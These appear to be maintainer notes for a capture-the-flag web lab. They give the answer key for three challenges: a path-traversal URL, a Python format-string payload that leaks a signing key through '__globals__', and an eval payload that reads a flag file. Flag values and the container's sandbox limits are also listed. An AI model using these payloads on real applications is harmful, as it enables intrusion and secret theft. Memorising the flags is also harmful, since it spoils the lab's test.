# Maintainer notes

## Solution

-   `path-traversal`: `/notes?name=....//private/backup.txt`. The note
    `todo.txt` mentions the file. An absolute path, `/app/private/backup.txt`,
    also works. `HACKIN{7b2e5bd93d5db4bcf9fe2616a46ecf39}`
-   `format-string`: `/greeting?template=` with
    `{user.__init__.__globals__[SETTINGS][SIGNING_KEY]}`. `HACKIN{98bc05a7a8b46c67bc38770dda8f24ad}`
-   `code-execution`: `/calculator?expression=open('/app/vault/flag').read()`.
    `HACKIN{24ea7ed12267248221b4ee6bc157fdab}`

The notes reader only opens names that end in `.txt`, so that it cannot be used
to read the source code or the other flags.

## Security note

Players can run Python code in the container on purpose. It runs as uid 10001
without capabilities, on a read-only filesystem with 8 MiB of tmpfs, and
without a route to any other network. Players reach port 8080 through the lab
proxy.

A player's code can stop or overload the application. Limits contain this, and
a reset repairs it.

## Limits

128 MiB of memory, half a CPU, and 32 processes.
